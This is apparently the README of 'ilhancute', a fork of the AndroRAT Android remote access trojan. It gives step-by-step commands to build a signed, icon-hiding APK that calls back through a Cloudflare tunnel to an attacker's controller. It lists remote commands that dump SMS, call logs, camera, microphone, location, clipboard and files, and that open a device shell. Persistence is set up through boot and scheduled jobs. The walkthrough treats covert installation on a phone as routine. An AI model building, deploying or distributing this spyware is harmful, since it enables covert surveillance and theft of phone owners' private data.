# ilhancute

Cloudflare-Tunnel edition of AndroRAT. It keeps AndroRAT's mechanism (a Python
TCP controller + an Android APK that connects back to it), but can expose the
controller through a **Cloudflare Quick Tunnel** (`trycloudflare.com`), so you
do **not** need a public IP or port-forwarding to receive connections.

---

## 1. Requirements

| Tool | Needed for | Notes |
| --- | --- | --- |
| `python3` | everything | 3.6+ |
| `java` (JRE 8+) | `--build` only | runs `apktool.jar` and `sign.jar` |
| `cloudflared` | `--tunnel` only | free binary, no Cloudflare account needed for quick tunnels |
| `aapt` / `aapt2` | rebuilding resources | only when the bundled apktool binaries cannot run on your CPU |
| `pip` | optional | only for `pyngrok` (`requirements.txt`) |

The Android app itself is the pre-built smali tree in `Compiled_apk/`.

---

## 2. Install

### Debian / Ubuntu / Kali (x86_64 or arm64)

```bash
git clone https://github.com/ilhan-pk/ilhancute.git
cd ilhancute
bash setup.sh
```

`setup.sh` checks python3/java/pip, installs `requirements.txt`, downloads
`cloudflared` for your CPU if it is missing, and installs `aapt`/`aapt2`.

### Termux (Android)

```bash
pkg update && pkg install python git openjdk-17 cloudflared
git clone https://github.com/ilhan-pk/ilhancute.git
cd ilhancute
pip install -r requirements.txt   # optional, only pyngrok
```

`cloudflared` is available in Termux as a package. If you prefer a manual
binary instead:

```bash
curl -L -o cloudflared https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64
chmod +x cloudflared
```

---

## 3. Run the controller (shell)

All commands run from the repository root.

### 3.1 Local mode (LAN)

```bash
python3 ilhancute/ilhancute.py --shell -p 8000
```

The controller binds `127.0.0.1:8000` by default. For a device on the same
network, run the original server instead, which binds `0.0.0.0`:

```bash
python3 androRAT.py --shell -i 0.0.0.0 -p 8000
```

### 3.2 Tunnel mode (no public IP)

```bash
python3 ilhancute/ilhancute.py --shell --tunnel -p 8000
```

What happens:

1. the Python TCP server listens on `127.0.0.1:8000`;
2. `cloudflared tunnel --url tcp://127.0.0.1:8000` is started;
3. the public URL is parsed from cloudflared's output and printed:

```
[INFO] Share this URL with the controller:
  https://xxxx-yyyy-zzzz.trycloudflare.com
[INFO] The tunnel stays alive as long as this tool runs (Ctrl+C to stop).
```

Keep it running while the device is connected. `Ctrl+C` stops everything.

> Tip: the URL changes every time you restart the tunnel. Save it:
> `python3 ilhancute/ilhancute.py --shell --tunnel | tee tunnel.log`

---

## 4. Build the APK

### 4.1 Classic build (IP + port baked in)

```bash
python3 ilhancute/ilhancute.py --build -i 192.168.1.10 -p 8000 -o evil.apk
```

`-i` must be an IP or hostname reachable from the phone, `-p` the port the
controller listens on.

### 4.2 Tunnel build (no IP needed)

```bash
python3 ilhancute/ilhancute.py --build --tunnel -p 8000 -o evil.apk
```

This starts the local server, creates the quick tunnel, takes the generated
hostname, patches the APK config with `hostname` + port `443`, builds and signs
the APK, and keeps the tunnel alive until `Ctrl+C`.

### Options

| Flag | Meaning |
| --- | --- |
| `-o, --output <name>` | output APK name (default `karma.apk`) |
| `-icon` | keep the launcher icon visible after install |
| `--cloudflared <path>` | use a specific `cloudflared` binary |
| `-p, --port` | local controller port (default `8000`) |

By default the app icon is **hidden** after the first launch
(`config.icon = true` in the smali means hide; `-icon` sets it visible).

### What the build does

1. `utils.build()` patches `Compiled_apk/smali/com/example/reverseshell2/config.smali`
   (IP/hostname, port, icon flag);
2. it assembles a temporary apktool project (manifest, `apktool.yml`,
   `smali/`, `res/`, `resources.arsc`);
3. `java -jar Jar_utils/apktool.jar b <project> -o <apk>`;
4. `java -jar Jar_utils/sign.jar -a <apk> --overwrite` signs it.

The result is a signed, installable APK (enable "install unknown apps" on the
device).

---

## 5. Interpreter commands

Once the device connects you get a prompt `Interpreter:/>`:

```
deviceInfo            basic device info
camList               list cameras
takepic <id>          take a picture
startVideo <id>       start video recording
stopVideo             stop and download the video
startAudio            record audio
stopAudio             stop and download the audio
getSMS inbox|sent     dump SMS
getCallLogs           dump call logs
shell                 interactive shell on the device
vibrate <n>           vibrate n times
getLocation           current GPS location
getIP                 device IP
getSimDetails         SIM/phone details
getClipData           clipboard text
getMACAddress         MAC address
filelist              file tree (END123 framed)
sysinfo               system info
phoneinfo             phone details
siminfo               SIM details
screenshot            screenshot (IMAGE + base64)
screenrecord          start screen recording
stopscreenrecord      stop and download the recording
flashlight            toggle flashlight
clear                 clear the screen
exit                  quit
```

`get <file>` downloads a file from the device and `put <file>` uploads one
(inside `shell`).

---

## 6. Example walkthrough (a person's first session)

Meet Alex, who has a Kali laptop and an Android phone on the same Wi-Fi.
This is the whole flow, end to end.

**Step 1 - get the code and tools**

```bash
git clone https://github.com/ilhan-pk/ilhancute.git
cd ilhancute
bash setup.sh
```

**Step 2 - start the controller with a tunnel**

```bash
python3 ilhancute/ilhancute.py --shell --tunnel -p 8000
```

The terminal shows the banner and then:

```
[INFO] Share this URL with the controller:
  https://quiet-river-seven-star.trycloudflare.com
[INFO] The tunnel stays alive as long as this tool runs (Ctrl+C to stop).
```

**Step 3 - build an APK that knows the URL**

In a second terminal:

```bash
python3 ilhancute/ilhancute.py --build --tunnel -p 8001 -o myapp.apk
```

The tool creates its own tunnel, bakes `quiet-river-seven-star.trycloudflare.com`
(port 443) into `config.smali`, runs apktool + the signer, and prints:

```
[SUCCESS] Successfully signed the apk myapp.apk
```

**Step 4 - install it**

Alex copies `myapp.apk` to the phone (USB, `python3 -m http.server`, etc.),
opens it, allows "install unknown apps", installs it and grants the runtime
permissions. The launcher icon disappears after the first start - that is the
intended behaviour (`-icon` keeps it visible).

**Step 5 - the phone connects back**

A few seconds later the controller prints:

```
Got connection from ('127.0.0.1', 40598)
Interpreter:/>
```

**Step 6 - use it**

```
Interpreter:/> deviceInfo
Interpreter:/> getCallLogs
Interpreter:/> filelist
Interpreter:/> getSMS inbox
Interpreter:/> screenshot
Interpreter:/> flashlight
Interpreter:/> shell
android@shell:~$ ls /sdcard
...
android@shell:~$ exit
Interpreter:/> exit
```

Files (images, SMS dumps, call logs, recordings) are saved under `Dumps/`
in the repo folder.

**Step 7 - stop**

`Ctrl+C` in the controller terminal closes the tunnel. The next run gets a new
URL, so rebuild the APK (or re-run `--build --tunnel`) after restarting.

## 7. Sharing the APK and URL

The tool prints the tunnel URL; the APK is saved locally:

- APK: `evil.apk` (or `-o` name) in the repo root
- URL: `TUNNEL_URL.txt` (if you saved it) or the terminal output

Share the APK however you like (e.g. local HTTP server) and keep the
controller + tunnel running on the machine that receives the connection.

---

## 8. Android compatibility (5 → 15)

The app declares the full permission set (camera, mic, SMS, call logs, fine
location, storage, phone state, foreground service, notifications, ...), and
persists via `BOOT_COMPLETED`, a JobScheduler job (every 15 min) and a sticky
service. On Android 6+ runtime permissions must be granted in the app/system
settings; on Android 13+ notification permission is also requested; on
Android 14/15 foreground services require the matching
`FOREGROUND_SERVICE_*` permissions (already in the manifest).

---

## 9. Troubleshooting

| Problem | Fix |
| --- | --- |
| `cloudflared not found` | install it or pass `--cloudflared /path/to/cloudflared` |
| tunnel provisioning `429` | Cloudflare rate limit; wait a minute and retry |
| `aapt2` crash (`exit code = 132`) on ARM | the apktool jar bundles x86 binaries; install system `aapt`/`aapt2` and patch the jar, or build without `res/` |
| `Java not installed or found` | install a JRE (`pkg install openjdk-17`, `apt install default-jre-headless`) |
| APK not installing | allow unknown sources; uninstall the old package first |
| no connection | check the baked hostname/port, keep the controller running, and make sure the tunnel URL is still active |

### Important note about raw TCP through quick tunnels

Cloudflare quick tunnels are HTTP-oriented. For a raw TCP origin
(`tcp://127.0.0.1:8000`) the **connecting side** normally also needs
`cloudflared`:

```bash
cloudflared access tcp --hostname xxxx.trycloudflare.com --url localhost:8000
```

An Android app using a plain socket cannot do that, so `--tunnel` is most
useful when the client speaks HTTP/WebSocket through the tunnel, or when you
connect the controller side with `cloudflared access tcp`. If you need plain
TCP from the phone, use the classic build with `-i <your-ip>` on a reachable
network (or a VPS with a public IP).

---

## 10. Repository layout

```
ilhancute/
  ilhancute.py           CLI (--shell / --build / --tunnel)
  cloudflared_tunnel.py  cloudflared wrapper (locate, spawn, parse URL)
utils.py                 controller server, build(), get_shell()
androRAT.py              original CLI
Compiled_apk/            apktool project (smali payload)
Android_Code/            Android Studio sources
Jar_utils/               apktool.jar, sign.jar
setup.sh                 prerequisite installer
evil.apk                 built example APK
```
